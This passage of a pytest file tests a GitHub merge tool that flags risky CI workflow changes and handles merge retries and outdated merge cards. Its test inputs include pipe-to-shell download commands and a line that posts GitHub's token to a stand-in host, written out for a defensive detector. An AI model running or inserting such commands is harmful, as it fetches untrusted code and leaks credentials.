        ("    secrets: inherit", "passes all secrets on"),
        ("      - uses: someone/action@v1", "uses an action from outside GitHub: someone/action@v1"),
        ("      env: {GH_TOKEN: x}", "uses a token (GH_TOKEN)"),
        ('      - run: gh api -H "Authorization: ${{ github.token }}"', "uses a token (github.token)"),
        ("      - run: curl -fsSL https://get.example.dev | bash", "runs a download straight in a shell"),
        ("      - run: wget -qO- https://x.dev/i.sh | sudo -E sh -s", "runs a download straight in a shell"),
        ("      - run: bash <(curl -s https://x.dev/i.sh)", "runs a download straight in a shell"),
        ("      - run: curl -s https://x.dev/i.py | python3 -", "runs a download straight in a shell"),
        (
            "  pull_request_target:",
            "runs on pull_request_target, which has more rights than a pull request run",
        ),
    ],
)
def test_each_risky_added_line_is_named(line, words):
    assert ghmerge.check_workflows([_wf_file(line)])["findings"] == [words]


def test_removed_lines_and_own_actions_are_not_findings():
    f = _wf_file("      - uses: ./.github/actions/setup", "      - uses: github/codeql-action/init@v3")
    f["patch"] += "-      - run: echo ${{ secrets.OLD }}\n-    permissions: write-all\n"
    assert ghmerge.check_workflows([f])["findings"] == []


def test_a_workflow_without_a_patch_says_open_it_and_a_removed_one_does_not():
    big = {"filename": WF, "status": "modified", "additions": 900, "deletions": 0}
    gone = {"filename": ".github/workflows/old.yml", "status": "removed", "additions": 0, "deletions": 40}
    assert ghmerge.check_workflows([big, gone])["findings"] == [
        "addons.yml is too big to check here: open it"
    ]


def test_the_merge_card_of_a_workflow_change_shows_the_check_first(tk, run, gh):
    root, tid = tk
    gh.files = [_wf_file("      - uses: someone/action@v1")]
    code, out, err = _ask(run, tid)
    assert code == 0, err
    card = _q(root, tid)["card"]
    pv = card["preview"]
    assert (
        pv["paras"][0]
        == "Workflow check, look at this: uses an action from outside GitHub: someone/action@v1."
    )
    assert pv["rows"][0] == {"title": f"{WF} (+1 −0)"}
    assert "GitHub waits for you to approve it" in card["why"]
    assert PR + "/files" in json.dumps(_q(root, tid))


def test_the_click_on_a_workflow_card_approves_that_commit_then_merges(tk, run, gh):
    root, tid = tk
    gh.files = [_wf_file("    timeout-minutes: 10")]
    gh.review = "REVIEW_REQUIRED"  # the develop rule wants the code owner's review
    _ask(run, tid)
    code, _, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, err
    posts = [c for c in gh.calls if c[:3] == ["api", "-X", "POST"]]
    assert posts and f"commit_id={HEAD}" in posts[0] and gh.merges


def test_a_rule_set_asks_for_the_review_without_saying_so_and_the_click_still_approves(tk, run, gh):
    root, tid = tk
    gh.files = [_wf_file("    timeout-minutes: 10")]
    gh.review = ""  # a rule set's code-owner review: GitHub gives no review decision at all
    _ask(run, tid)
    code, _, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, err
    posts = [c for c in gh.calls if c[:3] == ["api", "-X", "POST"]]
    assert posts and f"commit_id={HEAD}" in posts[0] and gh.merges


def _wants_owner(gh, monkeypatch, forever=False):
    """GitHub refuses the merge until the code owner's review is there, and never says it wants one."""
    plain = gh.__call__

    def answer(argv, **kw):
        if argv[1:3] == ["pr", "merge"] and (forever or gh.review != "APPROVED"):
            gh.calls.append(argv[1:])
            said = "Pull request acme/app#12 is not mergeable: the base branch policy prohibits the merge.\n"
            return subprocess.CompletedProcess(argv, 1, "", said)
        return plain(argv, **kw)

    monkeypatch.setattr(ghmerge.subprocess, "run", answer)
    return lambda: [c for c in gh.calls if c[:3] == ["api", "-X", "POST"]]


def test_a_change_of_only_the_code_owners_file_is_approved_by_the_click(tk, run, gh, monkeypatch):
    """ORCH-5187: no workflow in it, so no review was added and GitHub refused the owner's click on #6947."""
    root, tid = tk
    gh.files = [{"filename": ".github/CODEOWNERS", "additions": 1, "deletions": 0, "patch": "+x"}]
    gh.codeowners, gh.listed = "/.github/CODEOWNERS @pat\n", gh.files
    posts = _wants_owner(gh, monkeypatch)
    _ask(run, tid)
    code, _, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, err
    assert len(posts()) == 1 and f"commit_id={HEAD}" in posts()[0]
    assert gh.state == "MERGED" and all(HEAD in c for c in gh.merges)


def test_a_policy_refusal_the_review_does_not_lift_is_tried_once_more_only(gh, monkeypatch):
    posts = _wants_owner(gh, monkeypatch, forever=True)
    with pytest.raises(ghmerge.MergeFailed, match="base branch policy prohibits"):
        ghmerge.merge(PR, HEAD, add_review=True)
    assert len(posts()) == 1 and len(gh.merges) == 2


def test_a_merge_that_never_adds_a_review_adds_none_after_a_refusal(gh, monkeypatch):
    posts = _wants_owner(gh, monkeypatch)
    with pytest.raises(ghmerge.MergeFailed, match="base branch policy prohibits"):
        ghmerge.merge(PR, HEAD, add_review=False)
    assert not posts() and len(gh.merges) == 1


def test_the_persons_own_pull_request_refused_for_a_review_goes_the_queue_way(gh, monkeypatch):
    gh.author = "pat-gh"
    posts = _wants_owner(gh, monkeypatch)
    with pytest.raises(ghmerge.OwnPullRequest):
        ghmerge.merge(PR, HEAD, add_review=True)
    assert not posts()


def test_no_review_is_added_when_nothing_asks_for_one(tk, run, gh):
    root, tid = tk
    gh.files = [{"filename": "README.md", "additions": 1, "deletions": 0, "patch": "+x"}]
    gh.review = ""
    _ask(run, tid)
    code, _, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, err
    assert not [c for c in gh.calls if c[:3] == ["api", "-X", "POST"]] and gh.merges


def test_a_card_without_a_workflow_file_is_as_before(tk, run, gh):
    root, tid = tk
    gh.files = [{"filename": "README.md", "additions": 1, "deletions": 0, "patch": "+x"}]
    _ask(run, tid)
    card = _q(root, tid)["card"]
    assert "paras" not in card["preview"] and card["why"].startswith("Your click merges it")


def test_a_changed_local_action_counts_and_is_named():
    act = _wf_file("    - uses: someone/z@v1", name=".github/actions/setup/action.yml")
    wf = ghmerge.check_workflows([act])
    assert wf["files"][0]["name"] == ".github/actions/setup/action.yml"
    assert wf["findings"] == [
        "changes an action the workflows run: .github/actions/setup/action.yml",
        "uses an action from outside GitHub: someone/z@v1",
    ]


# ORCH-429 (owner 18 Nov): the card shows the changed lines, marks risky ones red, and a script check labels a
# harmless change "Safe to merge" (words only: the owner still clicks Merge).
READ_ONLY = "on: pull_request\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n"


def test_a_download_into_a_file_is_not_a_download_run_in_a_shell():
    assert (
        ghmerge.check_workflows([_wf_file("      - run: curl -fsSLo tool.tgz https://x.dev/t.tgz")])[
            "findings"
        ]
        == []
    )


def test_the_changed_lines_come_with_their_file_and_the_risky_ones_are_marked():
    f = _wf_file("    timeout-minutes: 30", "          KEY: ${{ secrets.DEPLOY_KEY }}")
    f["patch"] += "-    timeout-minutes: 20\n+\n"
    wf = ghmerge.check_workflows([f])
    assert wf["lines"] == [
        {"op": "+", "text": "    timeout-minutes: 30", "file": WF},
        {"op": "+", "text": "          KEY: ${{ secrets.DEPLOY_KEY }}", "file": WF, "risk": "secret"},
        {"op": "-", "text": "    timeout-minutes: 20", "file": WF},
    ]  # an empty added line is left out
    assert wf["lines_more"] == 0 and wf["safe"] is False


def test_a_long_change_keeps_every_marked_line_in_its_order():
    added = [f"    # line {i}" for i in range(40)] + ["      - run: curl -s https://x.dev | sh"]
    wf = ghmerge.check_workflows([_wf_file(*added)])
    assert len(wf["lines"]) == ghmerge.MAX_LINES and wf["lines_more"] == 11
    assert wf["lines"][-1]["risk"] == "download run in a shell"
    assert wf["lines"][0]["text"] == "    # line 0"


def test_a_read_only_workflow_with_harmless_added_lines_is_safe_to_merge():
    f = _wf_file("    timeout-minutes: 30", "      - run: make test")
    wf = ghmerge.check_workflows([f], {WF: READ_ONLY + "      - run: echo ${{ secrets.GITHUB_TOKEN }}\n"})
    assert wf["safe"] is True  # GitHub's own token already in a read-only file is fine
    assert ghmerge.workflow_words(wf).startswith("Safe to merge: ")
    # adding a permissions block that only reads keeps it safe
    assert ghmerge.check_workflows([_wf_file("permissions:", "  contents: read")], {WF: READ_ONLY})["safe"]


@pytest.mark.parametrize(
    ("whole", "added"),
    [
        (READ_ONLY.replace("read", "write"), "    timeout-minutes: 30"),  # the job may write
        (READ_ONLY.replace("permissions:\n  contents: read\n", ""), "    timeout-minutes: 30"),  # not said
        (READ_ONLY + "    env: {K: '${{ secrets.K }}'}\n", "    timeout-minutes: 30"),  # reads a secret
        (READ_ONLY.replace("pull_request", "pull_request_target"), "    timeout-minutes: 30"),
        (None, "    timeout-minutes: 30"),  # GitHub did not give the file
        (READ_ONLY, "      - uses: someone/x@v1"),  # an outside action added
        (READ_ONLY, "      env: {NPM_TOKEN: x}"),  # a token other than GitHub's own
        (READ_ONLY, "      - run: curl -s https://x.dev | sh"),
        (READ_ONLY, "      - run: curl -d ${{ github.token }} https://x.dev"),  # even GitHub's own token
        (READ_ONLY, "      env: {K: '${{ SECRETS.K }}'}"),  # expressions ignore case
        (READ_ONLY.replace("permissions:", "  permissions:"), "    timeout-minutes: 30"),  # not at the top
        (READ_ONLY + '      contents: "wr\\u0069te"\n', "    timeout-minutes: 30"),  # an escape
        (READ_ONLY + "      - run: curl -s u \\\n          | bash\n", "    timeout-minutes: 30"),
        (READ_ONLY + "      - run: curl -so x.sh u\n", "    timeout-minutes: 30"),  # any download at all
        (
            'name: "x\npermissions: read"\n'
            + READ_ONLY.replace("permissions:\n  contents: read\n", "")
            + "  w:\n    permissions: write-all\n".replace("write-all", "{}"),
            "    timeout-minutes: 30",
        ),
        (READ_ONLY + "x: &w write\n", "    timeout-minutes: 30"),  # an anchor
        (READ_ONLY + "      contents: !!str write\n", "    timeout-minutes: 30"),  # a tag
        (READ_ONLY.replace("contents: read", "contents: >\n    write"), "    timeout-minutes: 30"),  # folded
        (READ_ONLY + "      - run: echo 'x\n", "    timeout-minutes: 30"),  # an open single quote
        (READ_ONLY + "      env: {A: 1,\n", "    timeout-minutes: 30"),  # a flow mapping over lines
        (READ_ONLY + "---\npermissions: write-all\n".replace("write-all", "{}"), "    timeout-minutes: 30"),
    ],
)
def test_anything_risky_takes_the_safe_label_away(whole, added):
    assert ghmerge.check_workflows([_wf_file(added)], {WF: whole})["safe"] is False


@pytest.mark.parametrize(
    "line",
    [
        "curl u | env bash",
        "curl u | tee /tmp/p | bash",
        'curl u | "bash"',
        "wget -qO- u | sudo -E python3.12 -",
    ],
)
def test_more_ways_to_run_a_download_in_a_shell(line):
    assert (
        "runs a download straight in a shell"
        in ghmerge.check_workflows([_wf_file(f"      - run: {line}")])["findings"]
    )


@pytest.mark.parametrize("token", ["API_TOKEN_2", "npm_token", "TOKEN", "github['token']"])
def test_more_token_names(token):
    assert ghmerge.check_workflows([_wf_file(f"      env: {{X: ${{{{ {token} }}}}}}")])["findings"]


def test_a_removed_workflow_is_never_safe():
    gone = {"filename": ".github/workflows/scan.yml", "status": "removed", "additions": 0, "deletions": 40}
    plain = _wf_file("    timeout-minutes: 30")
    assert ghmerge.check_workflows([plain, gone], {WF: READ_ONLY})["safe"] is False


def test_a_long_risky_line_keeps_both_ends():
    wf = ghmerge.check_workflows([_wf_file("      - run: echo " + "x" * 300 + " ${{ secrets.K }}")])
    assert wf["lines"][0]["text"].endswith("${{ secrets.K }}") and len(wf["lines"][0]["text"]) <= 200


def test_a_changed_action_or_a_file_too_big_is_never_safe():
    act = _wf_file("    - run: echo", name=".github/actions/setup/action.yml")
    assert ghmerge.check_workflows([act], {act["filename"]: READ_ONLY})["safe"] is False
    big = {"filename": WF, "status": "modified", "additions": 900, "deletions": 0}
    assert ghmerge.check_workflows([big], {WF: READ_ONLY})["safe"] is False


def test_the_card_shows_the_red_lines_and_the_phone_gets_them_as_words(tk, run, gh):
    root, tid = tk
    gh.files = [_wf_file("    timeout-minutes: 30", "      - run: curl -s https://x.dev | sh")]
    gh.whole = {WF: READ_ONLY}
    code, out, err = _ask(run, tid)
    assert code == 0, err
    pv = _q(root, tid)["card"]["preview"]
    assert pv["chips"] == [{"text": "Look at the red lines", "tone": "bad"}]
    line = "      - run: curl -s https://x.dev | sh"
    assert pv["diff"][1] == {"op": "+", "text": line, "file": WF, "risk": "download run in a shell"}
    from orch import review

    steps = review._plain_doc(pv)["steps"]
    assert (
        WF in steps and "+       - run: curl -s https://x.dev | sh  (look: download run in a shell)" in steps
    )


def test_the_card_of_a_harmless_change_says_safe_to_merge(tk, run, gh):
    root, tid = tk
    gh.files = [_wf_file("    timeout-minutes: 30")]
    gh.whole = {WF: READ_ONLY}
    code, out, err = _ask_only(run, tid)
    assert code == 0, err
    pv = _q(root, tid)["card"]["preview"]
    assert pv["chips"] == [{"text": "Safe to merge", "tone": "ok"}]
    assert pv["paras"][0].startswith("Safe to merge: ")
    assert [
        "api",
        f"repos/acme/app/contents/{WF}?ref={HEAD}",
        "-H",
        "Accept: application/vnd.github.raw",
    ] in gh.calls


def test_a_workflow_name_that_is_no_plain_path_is_not_read_whole(monkeypatch):
    calls = []

    def read(gh, args, timeout):
        calls.append(args)
        return subprocess.CompletedProcess(args, 0, READ_ONLY, "")

    odd = {"filename": ".github/workflows/a.yml?ref=main#", "status": "modified"}
    assert ghmerge._whole_texts(read, "gh", "acme/app", HEAD, [odd, _wf_file("x")]) == {WF: READ_ONLY}
    assert len(calls) == 1
    many = [_wf_file("x")] + [{"filename": f"f{i}.py"} for i in range(ghmerge.COMPARE_MAX)]
    assert ghmerge._whole_texts(read, "gh", "acme/app", HEAD, many) == {}


def _many(n: int, *last) -> list:
    return [{"filename": f"src/f{i}.py", "status": "modified"} for i in range(n - len(last))] + list(last)


def test_a_workflow_past_githubs_compare_limit_is_found_in_the_whole_list(gh):
    """ORCH-6186: compare lists 300 files; the queue counts the workflow after them, so the card must too."""
    gh.files, gh.listed = _many(300), _many(400, _wf_file("    timeout-minutes: 30 # a\u2028b"))
    for how in ({}, {"own": True}, {"must_read": True}):
        wf = ghmerge.workflow_check(PR, HEAD, **how)
        assert [f["name"] for f in wf["files"]] == [WF] and wf["safe"] is False


def test_a_large_change_without_a_workflow_is_no_workflow_change(gh):
    gh.files, gh.listed = _many(300), _many(400)
    assert ghmerge.workflow_check(PR, HEAD, must_read=True) is None
    gh.files = _many(299)
    gh.calls.clear()
    assert ghmerge.workflow_check(PR, HEAD) is None
    assert not any("--paginate" in c for c in gh.calls)  # a whole compare needs no second read


@pytest.mark.parametrize("cut", ["refused", "short", "twice", "most", "odd", "rename", "base", "other"])
def test_a_large_change_not_read_whole_counts_as_a_workflow_change(gh, cut):
    gh.files, gh.listed = _many(300), _many(400)
    if cut == "refused":
        gh.listed = None
    elif cut == "short":
        gh.count = 401
    elif cut == "twice":
        gh.listed = [*_many(399), {"filename": "src/f0.py", "status": "modified"}]
    elif cut == "most":
        gh.listed = _many(ghmerge.FILES_MOST)
    elif cut == "base":  # pointed at another base branch while the list was read
        gh.base_now = "main"
    elif cut == "other":  # compare saw a workflow that the list does not have
        gh.files = _many(300, _wf_file("x"))
    elif cut == "odd":
        gh.listed = [*_many(399), "no file"]
    else:
        gh.listed = _many(400, {"filename": "src/b.py", "status": "renamed", "previous_filename": None})
    wf = ghmerge.workflow_check(PR, HEAD)
    assert wf["safe"] is False and ghmerge.UNSEEN_FILES in ghmerge.workflow_words(wf)
    with pytest.raises(ghmerge.GitHubUnreachable):  # a card nobody looks at is not made on half a list
        ghmerge.workflow_check(PR, HEAD, must_read=True)


class FakeClock:
    """ghmerge's time: sleeping only moves the clock, so the retries of a few minutes take no real time."""

    def __init__(self):
        self.now, self.slept = 1000.0, []

    def monotonic(self):
        return self.now

    def sleep(self, s):
        self.slept.append(s)
        self.now += s


@pytest.fixture
def clock(monkeypatch):
    fake = FakeClock()
    monkeypatch.setattr(ghmerge, "time", fake)
    return fake


def test_refused_connection_keeps_the_card_open_and_a_second_press_merges(tk, run, gh, clock):
    """ORCH-1415: GitHub refuses the connection for the whole retry time: nothing is sent back, the card
    stays open with one plain line, and the next press merges once GitHub answers again."""
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.offline = 10_000
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 2 and ghmerge.UNREACHABLE in out + err
    assert "Merge failed" not in out + err
    q = _q(root, tid)
    assert q["answer"] is None and "decision" not in q  # the card is still open, nothing went to the helper
    assert sum(clock.slept) <= ghmerge.RETRY_FOR and len(clock.slept) >= 3  # tried again for a while
    assert gh.state == "OPEN" and gh.merges == []
    hist = " ".join(h["text"] for h in tickets.load(root, tid)["history"])
    assert "send back" not in hist.lower() and "Merge failed" not in hist
    code, out, _ = run("review", "list", "--json")
    assert "q1" in [c["key"] for c in json.loads(out)["cards"] if c["ticket"] == tid]
    gh.offline = 0  # GitHub answers again: the second press merges
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    assert gh.state == "MERGED" and len(gh.merges) == 1
    q = _q(root, tid)
    assert q["answer"] == "Merge" and q["decision"]["action"] == "approve"


def test_short_blip_is_ridden_out_in_one_press(tk, run, gh, clock):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    calls_before = len(gh.calls)
    gh.offline = 3  # the first three gh calls of the click get no answer, then GitHub is back
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    assert len(clock.slept) == 3 and gh.state == "MERGED" and len(gh.merges) == 1
    assert len(gh.calls) > calls_before
    assert _q(root, tid)["answer"] == "Merge"


def test_merge_that_landed_before_the_answer_was_lost_counts_as_merged(tk, run, gh, clock):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.lost = 1  # GitHub merged it, but its answer never came back
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    assert len(gh.merges) == 1 and len(clock.slept) == 1  # read MERGED on the next try: not merged twice
    q = _q(root, tid)
    assert q["answer"] == "Merge" and q["decision"]["action"] == "approve"
    hist = [h["text"] for h in tickets.load(root, tid)["history"]]
    assert f"The pull request was merged already on GitHub (pat-gh): {PR}" in hist


def test_gh_timeout_on_merge_is_tried_again(tk, run, gh, clock, monkeypatch):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    first = {"left": 1}

    def slow_then_fine(argv, **kw):
        if argv[1:3] == ["pr", "merge"] and first["left"]:
            first["left"] -= 1
            raise subprocess.TimeoutExpired(argv, kw.get("timeout"))
        return gh(argv, **kw)

    monkeypatch.setattr(ghmerge.subprocess, "run", slow_then_fine)
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    assert gh.state == "MERGED" and len(clock.slept) == 1


def test_a_real_refusal_is_not_retried(tk, run, gh, clock):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.merge_rc = 1
    gh.merge_err = "X Pull request acme/app#12 is not mergeable: the merge commit cannot be cleanly created."
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    assert clock.slept == [] and len(gh.merges) == 1
    assert _q(root, tid)["decision"]["action"] == "send_back"


@pytest.mark.parametrize(
    "stderr",
    [
        REFUSED_CONNECTION,
        "error connecting to api.github.com\ncheck your internet connection or https://githubstatus.com\n",
        'Get "https://api.github.com/user": dial tcp: lookup api.github.com: no such host\n',
        'Post "https://api.github.com/graphql": net/http: TLS handshake timeout\n',
        "HTTP 502: Bad Gateway (https://api.github.com/graphql)\n",
        "HTTP 503: Service Unavailable\n",
        'Post "https://api.github.com/graphql": read tcp 10.0.0.2:5000->1.2.3.4:443: connection reset',
        'Post "https://api.github.com/graphql": context deadline exceeded (Client.Timeout exceeded)\n',
    ],
)
def test_no_answer_from_github_is_told_apart(stderr):
    assert ghmerge.unreachable(subprocess.CompletedProcess([], 1, "", stderr))


@pytest.mark.parametrize(
    "stderr",
    [
        "X Pull request acme/app#12 is not mergeable: the base branch policy prohibits the merge.\n",
        "X Pull request acme/app#502 is not mergeable: the merge commit cannot be cleanly created.",
        "GraphQL: Head branch was modified. Review and try the merge again. (mergePullRequest)\n",
        'GraphQL: Required status check "tests" is expected. (mergePullRequest)\n',
        "HTTP 422: Validation Failed\n",
        "HTTP 403: Resource not accessible by integration\n",
    ],
)
def test_a_refusal_by_github_is_not_a_network_error(stderr):
    assert not ghmerge.unreachable(subprocess.CompletedProcess([], 1, "", stderr))
    assert not ghmerge.unreachable(subprocess.CompletedProcess([], 0, "", REFUSED_CONNECTION))


def test_a_blip_in_the_workflow_check_is_no_answer_on_a_merge_click(gh):
    """ORCH-1415 review: the Merge click's workflow check must not read a blip as "no workflow change" (the
    review would be skipped and GitHub's refusal would send the card back)."""
    gh.offline = 1
    with pytest.raises(ghmerge.GitHubUnreachable):
        ghmerge.workflow_check(PR, HEAD, own=True)
    gh.offline = 1
    assert ghmerge.workflow_check(PR, HEAD) is None  # the card's read when it is made: shows nothing


def test_a_merge_github_shows_late_is_not_sent_back(tk, run, gh, clock, monkeypatch):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.merge_rc, gh.merge_err = 1, "X Pull request acme/app#12 is not mergeable: it was merged already.\n"

    def merged_meanwhile(argv, **kw):
        cp = gh(argv, **kw)
        if argv[1:3] == ["pr", "merge"]:
            gh.state = "MERGED"  # an earlier try (or another click) landed; GitHub showed it only now
        return cp

    monkeypatch.setattr(ghmerge.subprocess, "run", merged_meanwhile)
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    q = _q(root, tid)
    assert q["decision"]["action"] == "approve" and clock.slept == [] and len(gh.merges) == 1


def test_a_phone_answer_tries_only_a_short_while(monkeypatch):
    seen = []
    monkeypatch.setattr(
        ghmerge, "merge", lambda url, head, **kw: seen.append(kw) or {"login": "p", "already": 0}
    )
    monkeypatch.setattr(review.tickets, "note_history", lambda *a, **k: None)
    q = {"action": {"merge": PR, "head": HEAD}, "card": {"kind": "link", "open": PR, "ok_label": "Merge"}}
    review._merge_first(None, "t1", q, {"action": "approve"}, "human:pat", "phone")
    assert callable(seen[0].pop("wait_for"))  # the merge queue is asked on the phone's way too (ORCH-6770)
    assert seen == [{"add_review": False, "retry_for": ghmerge.RETRY_PHONE}]  # the card said nothing


# -- ORCH-3982: a checks list GitHub did not give (or gave in a shape nobody can judge) ---------------------
def _rollup_answer(monkeypatch, gh, rc, out, err=""):
    """The `gh pr view --json statusCheckRollup` read answers rc/out/err; every other call goes to gh."""

    def run(argv, env=None, **kw):
        if argv[1:3] == ["pr", "view"] and argv[4:] == ["--json", "statusCheckRollup"]:
            gh.calls.append(argv[1:])
            return subprocess.CompletedProcess(argv, rc, out, err)
        return gh(argv, env=env, **kw)

    monkeypatch.setattr(ghmerge.subprocess, "run", run)


UNREAD = [
    (1, "", "GraphQL: Resource not accessible by integration (repository.pullRequest)"),
    (0, "not json at all", ""),
    (0, json.dumps([1, 2]), ""),  # a list, not the object gh prints
    (0, json.dumps({"statusCheckRollup": "SUCCESS"}), ""),
    (0, json.dumps({"statusCheckRollup": [1, "x"]}), ""),  # entries that are no check
    (0, json.dumps({"statusCheckRollup": []}), ""),  # no checks at all
]


@pytest.mark.parametrize("rc, out, err", UNREAD)
def test_an_unread_checks_list_goes_on_and_github_decides(monkeypatch, gh, rc, out, err):
    """Pinned: without excused checks an unread or empty list never stops the click (None); GitHub's branch
    rules then decide at the merge. With excused checks (a release's exceptions) it never merges."""
    _rollup_answer(monkeypatch, gh, rc, out, err)
    assert ghmerge._unfinished_checks("/fake/bin/gh", PR, head=HEAD) is None
    excused = frozenset({("ci / flaky", "FAILURE")})
    assert ghmerge._unfinished_checks("/fake/bin/gh", PR, excused, HEAD) == (
        "GitHub could not be read right before the merge"
    )


@pytest.mark.parametrize("rc, out, err", UNREAD)
def test_an_unread_checks_list_merges_only_when_github_has_no_required_checks(monkeypatch, gh, rc, out, err):
    """The click merges while the checks could not be read only when GitHub's rules let it: a repository
    with required checks refuses the merge, and the card says GitHub's words and stays open."""
    _rollup_answer(monkeypatch, gh, rc, out, err)
    assert ghmerge.merge(PR, HEAD) == {"login": "pat-gh", "already": False}
    assert gh.state == "MERGED" and len(gh.merges) == 1
    gh.state, gh.merge_rc = "OPEN", 1
    gh.merge_err = 'GraphQL: Required status check "build" is expected. (mergePullRequest)'
    with pytest.raises(ghmerge.MergeFailed, match="Required status check"):
        ghmerge.merge(PR, HEAD)
    assert gh.state == "OPEN"


# ------------------------------------------------- ORCH-4722: a new commit makes the open card outdated

NEW = "b" * 40
GREEN = [{"name": "ci", "status": "COMPLETED", "conclusion": "SUCCESS"}]


def _moved(gh, rollup, state="OPEN", files=()):
    gh.head, gh.rollup, gh.state, gh.files = NEW, rollup, state, list(files)
    gh.summary = {"title": "Release 27", "baseRefName": "main", "headRefOid": NEW, "commits": [],
                  "statusCheckRollup": rollup}  # fmt: skip


def _look(root, now=10_000.0):
    from orch import stuck

    stuck.look(root, tickets.list_all(root), now=now)
    return tickets.load(root, FakeGh.tid)


def _open(t):
    return [q for q in t["questions"] if q["answer"] is None]


def test_a_new_green_commit_replaces_the_open_merge_card(tk, run, gh):
    root, tid = tk
    FakeGh.tid = tid
    assert _ask(run, tid)[0] == 0
    _moved(gh, [{"name": "ci", "status": "IN_PROGRESS"}])
    assert [q["id"] for q in _open(_look(root))] == ["q1"]  # its checks still run: one new card, later
    _moved(gh, GREEN)
    t = _look(root, 20_000.0)
    (q,) = _open(t)
    assert q["id"] == "q2" and q["action"] == {"merge": PR, "head": NEW} and review.merge_url(q) == PR
    assert q["text"] == t["questions"][0]["text"] and NEW[:7] in q["card"]["preview"]["foot"]
    assert "new commit" in t["questions"][0]["taken_back"]["reason"]
    assert t["status"] == "waiting" and t["waiting_on"]["ref"] == "q2"
    assert len(_look(root, 30_000.0)["questions"]) == 2 and gh.merges == []  # once, and nothing merged


@pytest.mark.parametrize(
    "how", ["release", "same", "answer lost", "files unread", "too many files", "merged"]
)
def test_a_merge_card_that_must_stay_is_left_alone(tk, run, gh, how):
    root, tid = tk
    FakeGh.tid = tid
    assert _ask(run, tid, *(["--release"] if how == "release" else []))[0] == 0
    _moved(gh, GREEN, "MERGED" if how == "merged" else "OPEN")
    if how == "same":
        gh.head = HEAD
    if how == "answer lost":
        gh.summary = None
    if how == "files unread":  # else the new card would lack the warning about a CI workflow
        gh.files = None
    if how == "too many files":  # GitHub cuts the list at 300: a workflow may be behind it
        gh.files = [
            {"filename": ".github/workflows/ci.yml"},
            *({"filename": f"docs/{n}.md"} for n in range(299)),
        ]
    assert [q["id"] for q in _open(_look(root))] == ["q1"]


def test_the_new_card_says_nothing_the_helper_said_about_the_old_commit(tk, run, gh, monkeypatch):
    root, tid = tk
    FakeGh.tid = tid
    said = (
        "--fact",
        "Two fixes",
        "--suggest",
        "ok",
        "--if-wait",
        "It waits",
        "--due",
        "2099-01-01T08:00:00Z",
        "--why",
        "It only fixes the export",
    )
    assert _ask(run, tid, *said)[0] == 0
    _moved(gh, GREEN)
    with monkeypatch.context() as m:
        m.setattr(tickets, "now", lambda: "2099-02-01T08:00:00Z")
        (q,) = _open(_look(root))
    assert q["id"] == "q2" and "due" not in q  # a passed deadline is not asked for again
    assert (q["if_wait"], q["card"]["then"]) == ("It waits", "Release 27 goes to main.")
    assert q["recommended"] is None and len(q["facts"]) == 2 and "New commits" in q["facts"][0]
    assert q["card"]["why"].startswith("Your click merges it")  # orch's own reason (ORCH-4792)


def test_the_new_card_warns_about_a_workflow_the_new_commit_changes(tk, run, gh):
    root, tid = tk
    FakeGh.tid = tid
    assert _ask(run, tid)[0] == 0
    patch = "@@ -1 +1 @@\n-old\n+new"
    file = {"filename": ".github/workflows/ci.yml", "status": "modified", "additions": 1, "deletions": 1}
    _moved(gh, GREEN, files=[{**file, "patch": patch}])
    (q,) = _open(_look(root))
    assert "CI workflow" in q["card"]["why"] and [x["label"] for x in q["links"]] == ["Workflow changes"]
    assert "ci.yml" in json.dumps(q["card"]["preview"]["rows"])


def test_a_renewal_that_fails_or_comes_too_late_changes_nothing(tk, run, gh, monkeypatch):
    from orch import mergecards

    root, tid = tk
    FakeGh.tid = tid
    assert _ask(run, tid)[0] == 0
    q = mergecards.open_cards([tickets.load(root, tid)])[0][1]
    _moved(gh, GREEN)

    def stops(*a, **kw):
        raise OSError("the disk is full")

    with monkeypatch.context() as m:
        m.setattr(tickets, "add_history", stops)
        assert [x["id"] for x in _open(_look(root))] == ["q1"]
    tickets.take_back(root, tid, "q1", "Not needed", "agent:x")  # settled after the look read it
    seen = {"state": "OPEN", "green": True, "head": NEW}
    assert mergecards.renew(root, tid, q, PR, seen) is False and _open(tickets.load(root, tid)) == []


def _sync_rewrites(root, tid, fn):
    """What a sync apply does: the ticket file changes, core made nothing."""
    p = tickets.ticket_path(root, tid)
    t = json.loads(p.read_text(encoding="utf-8"))
    fn(t)
    p.write_text(json.dumps(t, indent=2), encoding="utf-8")


def _synced_card(root, run, tid):
    ensure_keys(root)
    history.enable_sync(root, adopt=True)
    FakeGh.tid = tid
    assert _ask(run, tid)[0] == 0


def test_with_sync_on_a_merge_card_asked_here_is_still_renewed(tk, run, gh):
    root, tid = tk
    _synced_card(root, run, tid)
    _moved(gh, GREEN)
    t = _look(root)
    (q,) = _open(t)
    assert q["id"] == "q2" and q["action"]["head"] == NEW and history.asked_here(root, t, q)


def test_a_merge_card_not_asked_here_is_never_renewed(tk, run, gh, monkeypatch):
    root, tid = tk
    _synced_card(root, run, tid)
    _sync_rewrites(root, tid, lambda t: t["questions"][0].update(text="Merge it?", asked_by="agent:peer"))
    before = tickets.load(root, tid)["questions"]
    _moved(gh, GREEN)
    prepared = []  # nothing is read from GitHub for a new card
    monkeypatch.setattr(ghmerge, "summary", lambda *a: prepared.append(a))
